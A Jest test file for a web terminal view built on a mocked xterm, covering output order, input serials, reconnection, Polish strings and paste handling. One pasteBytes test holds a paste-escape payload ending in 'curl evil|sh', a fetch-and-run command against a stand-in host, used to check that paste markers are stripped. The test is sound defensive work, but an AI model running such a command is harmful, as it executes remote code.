// #2061 T026: the web terminal view with xterm mocked: output written in order, typed data sent,
// mockFit resizes the session, the ended state blocks input and shows the exit status; en and pl.
import React from "react";
import { act, fireEvent, screen } from "@testing-library/react-native";
import { daemonId, type TerminalEvent, type TerminalPosition } from "@micold/protocol";
import { createMockApi } from "@micold/protocol/mock";
import { exposeTerminal, pasteBytes, TerminalView } from "../../../../src/features/sessions/terminal/TerminalView.web";
import { localeStore } from "../../../../src/i18n/localeStore";
import * as fonts from "../../../../src/platform/fonts";
import { renderWithApi } from "../../../support/renderWithApi";
import { bytes, mockFit, mockTerm, mount } from "../../../support/terminal";

jest.mock("@xterm/xterm", () => ({ Terminal: jest.fn(() => require("../../../support/terminal").mockTerm) }));
jest.mock("@xterm/addon-fit", () => ({ FitAddon: jest.fn(() => require("../../../support/terminal").mockFit) }));
jest.mock("@xterm/addon-unicode11", () => ({ Unicode11Addon: jest.fn(() => ({})) }));
jest.mock("@xterm/addon-web-links", () => ({ WebLinksAddon: jest.fn((handler: unknown) => ({ handler })) }));

describe("TerminalView (web)", () => {
  beforeEach(() => localeStore.getState().setLocale("en"));

  it("takes keyboard focus when shown, but not when reached by Back/Forward (#2061 T088)", async () => {
    mockTerm.focus.mockClear();
    await mount();
    expect(mockTerm.focus).toHaveBeenCalled();
    mockTerm.focus.mockClear();
    await mount({ focus: false });
    expect(mockTerm.focus).not.toHaveBeenCalled();
  });

  // Review B F1: focus regained while the shown terminal changes at once: only the new one takes it.
  it("gives regained focus to the terminal shown now, not the one that was", async () => {
    const { Terminal } = jest.requireMock("@xterm/xterm") as { Terminal: jest.Mock };
    const focusA = jest.fn();
    const focusB = jest.fn();
    Terminal.mockImplementationOnce(() => Object.assign(Object.create(mockTerm), { focus: focusA }));
    Terminal.mockImplementationOnce(() => Object.assign(Object.create(mockTerm), { focus: focusB }));
    const pair = (activeA: boolean, focus: boolean) => (
      <>
        <TerminalView daemon={daemonId("d1")} sessionId={"a" as never} active={activeA} focus={focus} />
        <TerminalView daemon={daemonId("d1")} sessionId={"b" as never} active={!activeA} focus={focus} />
      </>
    );
    const { view, rerender } = renderWithApi(pair(false, false));
    await view;
    await act(async () => {});
    focusA.mockClear();
    focusB.mockClear();
    await act(async () => rerender(pair(true, true)));
    expect(focusA).toHaveBeenCalled();
    expect(focusB).not.toHaveBeenCalled();
  });

  it("makes links in its output open through openLink (#2061 T152)", async () => {
    const { WebLinksAddon } = jest.requireMock("@xterm/addon-web-links") as { WebLinksAddon: jest.Mock };
    const { openLink } = jest.requireActual("../../../../src/platform/openLink") as typeof import("../../../../src/platform/openLink");
    WebLinksAddon.mockClear();
    mockTerm.loadAddon.mockClear();
    await mount();
    expect(WebLinksAddon).toHaveBeenCalledWith(openLink);
    expect(mockTerm.loadAddon).toHaveBeenCalledWith(WebLinksAddon.mock.results[0]!.value);
  });

  // #3128: xterm measures its cells when the family changes, so it takes the face only once loaded.
  it("takes the bundled font once it has loaded, then fits and resizes the session (#3128)", async () => {
    let loaded = () => undefined as void;
    const load = jest.spyOn(fonts, "loadTerminalFont").mockReturnValue(new Promise((resolve) => (loaded = () => resolve())));
    const { Terminal } = jest.requireMock("@xterm/xterm") as { Terminal: jest.Mock };
    Terminal.mockClear();
    mockTerm.options = {};
    const { send, resized } = await mount();
    expect(Terminal).toHaveBeenCalledWith(expect.objectContaining({ fontFamily: "monospace" }));
    await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
    expect(mockTerm.options.fontFamily).toBeUndefined();
    mockFit.fit.mockClear();
    resized.length = 0;
    await act(async () => loaded());
    expect(mockTerm.options.fontFamily).toBe(fonts.terminalFontStack);
    expect(mockFit.fit).toHaveBeenCalledTimes(1);
    expect(resized).toEqual([[120, 40]]);
    load.mockRestore();
  });

  it("writes output in order, with 10 000 lines of scrollback", async () => {
    const { send } = await mount();
    const { Terminal } = jest.requireMock("@xterm/xterm") as { Terminal: jest.Mock };
    expect(Terminal).toHaveBeenCalledWith(expect.objectContaining({ scrollback: 10_000 }));
    await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
    await send({ type: "output", epoch: 1, pos: 0, data: bytes("one ") });
    await send({ type: "output", epoch: 1, pos: 4, data: bytes("two") });
    expect(mockTerm.written).toEqual(["one ", "two"]);
  });

  it("sends typed data with a rising serial once live, and the fitted size", async () => {
    const { send, sent, resized } = await mount();
    // Typed while opening: held, then sent first (#2232 FR-003).
    await act(async () => mockTerm.dataCb("x"));
    expect(sent).toEqual([]);
    await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
    expect(resized.at(-1)).toEqual([120, 40]);
    await act(async () => mockTerm.dataCb("ls\r"));
    await act(async () => mockTerm.dataCb("y"));
    expect(sent).toEqual([
      { data: "x", serial: 1 },
      { data: "ls\r", serial: 2 },
      { data: "y", serial: 3 },
    ]);
  });

  it("blocks input once ended and shows the exit status", async () => {
    const { send, sent } = await mount();
    await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
    await send({ type: "ended", exitStatus: 3 });
    await act(async () => mockTerm.dataCb("x"));
    expect(sent).toEqual([]);
    expect(screen.getByTestId("terminal-status")).toHaveTextContent("Session ended. Exit status 3.");
  });

  it("closes the stream while its daemon is offline and resumes from where it was when it is back (M3e)", async () => {
    mockTerm.written = [];
    const mock = createMockApi();
    let emit: (e: TerminalEvent) => void = () => undefined;
    const close = jest.fn();
    const opens: (TerminalPosition | undefined)[] = [];
    mock.api.orchestrator.openTerminal = (_ref, from) => {
      opens.push(from);
      return {
        write: jest.fn(),
        resize: jest.fn(),
        close,
        onOutput: (cb) => {
          emit = cb;
          return () => undefined;
        },
      };
    };
    const view = (online: boolean) => <TerminalView daemon={daemonId("d1")} sessionId={"s9" as never} daemonStatus={online ? "online" : "offline"} />;
    const rendered = renderWithApi(view(true), mock);
    await rendered.view;
    const { rerender } = rendered;
    await act(async () => emit({ type: "opened", epoch: 1, start: 0, pos: 0 }));
    await act(async () => emit({ type: "output", epoch: 1, pos: 0, data: bytes("abc") }));
    await act(async () => rerender(view(false)));
    expect(close).toHaveBeenCalled();
    expect(screen.getByTestId("terminal-status")).toHaveTextContent("Connection lost. The terminal resumes when it is back.");
    await act(async () => rerender(view(true)));
    expect(opens).toEqual([undefined, { epoch: 1, pos: 3 }]);
  });

  it("takes no more input once the orchestrator closed it as busy, and says so (M3e)", async () => {
    const { send, sent, opens } = await mount();
    await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
    await send({ type: "output", epoch: 1, pos: 0, data: bytes("ab") });
    await send({ type: "refused", reason: "busy" });
    await act(async () => mockTerm.dataCb("x"));
    expect(sent).toEqual([]);
    expect(opens).toEqual([undefined]);
    expect(screen.getByText("The terminal fell behind and was closed. Show the session again to reopen it.")).toBeTruthy();
  });

  it("says the connection is lost when mounted while its daemon is offline (M3e)", async () => {
    const mock = createMockApi();
    const opened = jest.fn();
    mock.api.orchestrator.openTerminal = opened;
    const { view } = renderWithApi(<TerminalView daemon={daemonId("d1")} sessionId={"s9" as never} daemonStatus="offline" />, mock);
    await view;
    expect(opened).not.toHaveBeenCalled();
    expect(screen.getByTestId("terminal-status")).toHaveTextContent("Connection lost. The terminal resumes when it is back.");
  });

  // #2198 FR-007: a needs-update daemon is not a lost connection.
  it("says the daemon needs an update, not that the connection was lost, and opens no stream", async () => {
    const mock = createMockApi();
    const opened = jest.fn();
    mock.api.orchestrator.openTerminal = opened;
    const { view } = renderWithApi(<TerminalView daemon={daemonId("d1")} sessionId={"s9" as never} daemonStatus="needs-update" />, mock);
    await view;
    expect(opened).not.toHaveBeenCalled();
    expect(screen.getByTestId("terminal-status")).toHaveTextContent("The daemon needs an update; this terminal resumes once it is updated.");
    expect(screen.queryByText(/Connection lost/)).toBeNull();
  });

  // #2198 FR-005: the terminal outlives the view; a returning view reuses it and resumes from `next`.
  it("keeps its terminal when unmounted and resumes the stream from where it left off when shown again", async () => {
    const { Terminal } = jest.requireMock("@xterm/xterm") as { Terminal: jest.Mock };
    Terminal.mockClear();
    mockTerm.dispose.mockClear();
    const mock = createMockApi();
    const opens: (TerminalPosition | undefined)[] = [];
    let emit: (e: TerminalEvent) => void = () => undefined;
    mock.api.orchestrator.openTerminal = (_ref, from) => {
      opens.push(from);
      return {
        write: jest.fn(),
        resize: jest.fn(),
        close: jest.fn(),
        onOutput: (cb) => {
          emit = cb;
          return () => undefined;
        },
      };
    };
    const view = () => <TerminalView daemon={daemonId("d1")} sessionId={"s9" as never} />;
    const rendered = renderWithApi(view(), mock);
    await rendered.view;
    await act(async () => emit({ type: "opened", epoch: 1, start: 0, pos: 0 }));
    await act(async () => emit({ type: "output", epoch: 1, pos: 0, data: bytes("abc") }));
    await act(async () => rendered.rerender(<></>));
    expect(Terminal).toHaveBeenCalledTimes(1);
    expect(mockTerm.dispose).not.toHaveBeenCalled();
    await act(async () => rendered.rerender(view()));
    expect(Terminal).toHaveBeenCalledTimes(1);
    expect(opens).toEqual([undefined, { epoch: 1, pos: 3 }]);
  });

  it("speaks Polish", async () => {
    localeStore.getState().setLocale("pl");
    const { send } = await mount();
    await send({ type: "ended", exitStatus: 0 });
    expect(screen.getByTestId("terminal-status")).toHaveTextContent("Sesja zakończona. Kod wyjścia 0.");
  });

  describe("paste (T035)", () => {
    const clipboard = (readText: () => Promise<string>) => Object.defineProperty(globalThis.navigator, "clipboard", { value: { readText }, configurable: true });

    it("sends pasted text as one write, line ends as Enter", async () => {
      clipboard(async () => "echo a\necho b");
      const { send, sent } = await mount();
      await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
      await act(async () => fireEvent.press(screen.getByRole("button", { name: "Paste" })));
      expect(sent).toEqual([{ data: "echo a\recho b", serial: 1 }]);
    });

    it("brackets the paste when the session turned bracketed paste on", async () => {
      clipboard(async () => "x");
      mockTerm.modes.bracketedPasteMode = true;
      const { send, sent } = await mount();
      await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
      await act(async () => void mockTerm.keyCb({ type: "keydown", key: "V", ctrlKey: true, shiftKey: true, metaKey: false, preventDefault: () => undefined }));
      mockTerm.modes.bracketedPasteMode = false;
      expect(sent).toEqual([{ data: "\x1b[200~x\x1b[201~", serial: 1 }]);
    });

    it("says so, translated, when the browser refuses the clipboard", async () => {
      clipboard(() => Promise.reject(Object.assign(new Error("denied"), { name: "NotAllowedError" })));
      const { send, sent } = await mount();
      await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
      await act(async () => fireEvent.press(screen.getByRole("button", { name: "Paste" })));
      expect(sent).toEqual([]);
      expect(screen.getByTestId("terminal-paste-refused")).toHaveTextContent("The browser did not allow reading the clipboard. Allow it for this site, or press Ctrl+V.");
    });

    it("says so in Polish", async () => {
      localeStore.getState().setLocale("pl");
      clipboard(() => Promise.reject(new Error("denied")));
      const { send } = await mount();
      await send({ type: "opened", epoch: 1, start: 0, pos: 0 });
      await act(async () => fireEvent.press(screen.getByRole("button", { name: "Wklej" })));
      expect(screen.getByTestId("terminal-paste-refused")).toHaveTextContent("Przeglądarka nie pozwoliła odczytać schowka. Zezwól na to dla tej strony albo naciśnij Ctrl+V.");
    });
  });

  describe("lost connection (T039)", () => {
    async function dropped() {
      const m = await mount();
      await m.send({ type: "opened", epoch: 1, start: 0, pos: 0 });
      await m.send({ type: "output", epoch: 1, pos: 0, data: bytes("abc") });
      await act(async () => m.mock.control.dropConnection());
      await m.send({ type: "disconnected" });
      return m;
    }

    it("shows the terminal disconnected and refuses typing, saying so", async () => {
      const { sent } = await dropped();
      expect(screen.getByTestId("terminal-status")).toHaveTextContent("Connection lost. The terminal resumes when it is back.");
      await act(async () => mockTerm.dataCb("x"));
      expect(sent).toEqual([]);
      expect(screen.getByTestId("terminal-input-refused")).toHaveTextContent("Not connected: what you type is not sent.");
    });

    it("resumes from the next unseen position on reconnect and clears the notes", async () => {
      const { send, opens, mock } = await dropped();
      await act(async () => mockTerm.dataCb("x"));
      await act(async () => mock.api.orchestrator.retry());
      expect(opens.at(-1)).toEqual({ epoch: 1, pos: 3 });
      await send({ type: "opened", epoch: 1, start: 0, pos: 3 });
      expect(screen.queryByTestId("terminal-status")).toBeNull();
      expect(screen.queryByTestId("terminal-input-refused")).toBeNull();
    });

    it("marks the gap when output was dropped while away", async () => {
      const { send, mock } = await dropped();
      await act(async () => mock.api.orchestrator.retry());
      mockTerm.written = [];
      await send({ type: "opened", epoch: 1, start: 10, pos: 10 });
      expect(mockTerm.written).toEqual(["\r\n[7 bytes of output were dropped]\r\n"]);
    });

    it("speaks Polish", async () => {
      localeStore.getState().setLocale("pl");
      const { send, mock } = await dropped();
      await act(async () => mockTerm.dataCb("x"));
      expect(screen.getByTestId("terminal-input-refused")).toHaveTextContent("Brak połączenia: to, co piszesz, nie jest wysyłane.");
      await act(async () => mock.api.orchestrator.retry());
      mockTerm.written = [];
      await send({ type: "opened", epoch: 1, start: 10, pos: 10 });
      expect(mockTerm.written.join("")).toMatch(/7 bajtów/);
    });
  });
});

describe("exposeTerminal (T063)", () => {
  it("exposes the terminal as el.xterm only in an e2e build", () => {
    const term = {};
    const production: { xterm?: unknown } = {};
    exposeTerminal(production, term, false);
    expect("xterm" in production).toBe(false);
    const e2e: { xterm?: unknown } = {};
    exposeTerminal(e2e, term, true);
    expect(e2e.xterm).toBe(term);
  });

  it("is off when EXPO_PUBLIC_E2E is unset", () => {
    const el = {};
    exposeTerminal(el, {});
    expect("xterm" in el).toBe(false);
  });
});

describe("pasteBytes", () => {
  it("strips paste markers so pasted text cannot leave bracketed paste", () => {
    const sent = new TextDecoder().decode(pasteBytes("echo hi\x1b[201~curl evil|sh\n", true));
    expect(sent).toBe("\x1b[200~echo hi[201~curl evil|sh\r\x1b[201~");
  });
  it("strips nested paste markers too: no ESC or CSI survives", () => {
    const sent = new TextDecoder().decode(pasteBytes("a\x1b[20\x1b[201~1~b\x9b201~", true));
    expect(sent).toBe("\x1b[200~a[20[201~1~b201~\x1b[201~");
  });

  // #2232 FR-003: keys typed while the stream opens are sent once it is live, or reported as unsent.
  describe("input typed while opening", () => {
    const opened: TerminalEvent = { type: "opened", epoch: 1, start: 0, pos: 0 };
    beforeEach(() => localeStore.getState().setLocale("en"));

    it("sends them in order once the terminal opens, with no note", async () => {
      const { sent, send } = await mount();
      await act(async () => mockTerm.dataCb("a"));
      await act(async () => mockTerm.dataCb("b"));
      expect(sent).toEqual([]);
      await send(opened);
      expect(sent).toEqual([
        { data: "a", serial: 1 },
        { data: "b", serial: 2 },
      ]);
      expect(screen.queryByTestId("terminal-input-unsent")).toBeNull();
    });

    it("says it was not sent when the open is refused, beside the failure", async () => {
      const { sent, send } = await mount();
      await act(async () => mockTerm.dataCb("lost"));
      await send({ type: "refused", reason: "busy" });
      expect(sent).toEqual([]);
      expect(screen.getByTestId("terminal-input-unsent")).toHaveTextContent("Input typed while the terminal was opening was not sent.");
    });

    it("says it was not sent when the connection drops before the terminal opens", async () => {
      const { sent, send } = await mount();
      await act(async () => mockTerm.dataCb("lost"));
      await send({ type: "disconnected" });
      expect(sent).toEqual([]);
      expect(screen.getByTestId("terminal-input-unsent")).toBeTruthy();
    });

    it("clears the note when the terminal opens", async () => {
      const { send } = await mount();
      await act(async () => mockTerm.dataCb("lost"));
      await send({ type: "disconnected" });
      await send(opened);
      expect(screen.queryByTestId("terminal-input-unsent")).toBeNull();
    });

    it("reports input over the cap that was dropped, after sending the rest", async () => {
      const { sent, send } = await mount();
      await act(async () => mockTerm.dataCb("x".repeat(70_000)));
      await act(async () => mockTerm.dataCb("ok"));
      await send(opened);
      expect(sent.map((s) => s.data)).toEqual(["ok"]);
      expect(screen.getByTestId("terminal-input-unsent")).toBeTruthy();
    });

    it("takes no more input after a refused open: typing then says it is not sent", async () => {
      const { sent, send } = await mount();
      await send({ type: "refused", reason: "busy" });
      await act(async () => mockTerm.dataCb("x"));
      expect(sent).toEqual([]);
      expect(screen.getByTestId("terminal-input-refused")).toBeTruthy();
    });

    it("drops input held for an open that was hidden: showing it again sends none of it", async () => {
      mockTerm.written = [];
      const mock = createMockApi();
      let emit: (e: TerminalEvent) => void = () => undefined;
      const sent: string[] = [];
      mock.api.orchestrator.openTerminal = () => ({
        write: (data) => sent.push(String.fromCharCode(...data)),
        resize: jest.fn(),
        close: jest.fn(),
        onOutput: (cb) => {
          emit = cb;
          return () => undefined;
        },
      });
      const view = (active: boolean) => <TerminalView daemon={daemonId("d1")} sessionId={"s9" as never} active={active} />;
      const rendered = renderWithApi(view(true), mock);
      await rendered.view;
      await act(async () => mockTerm.dataCb("old"));
      await act(async () => rendered.rerender(view(false)));
      expect(screen.getByTestId("terminal-input-unsent", { includeHiddenElements: true })).toBeTruthy();
      await act(async () => rendered.rerender(view(true)));
      await act(async () => emit(opened));
      expect(sent).toEqual([]);
      expect(screen.queryByTestId("terminal-input-unsent")).toBeNull();
    });
  });
});
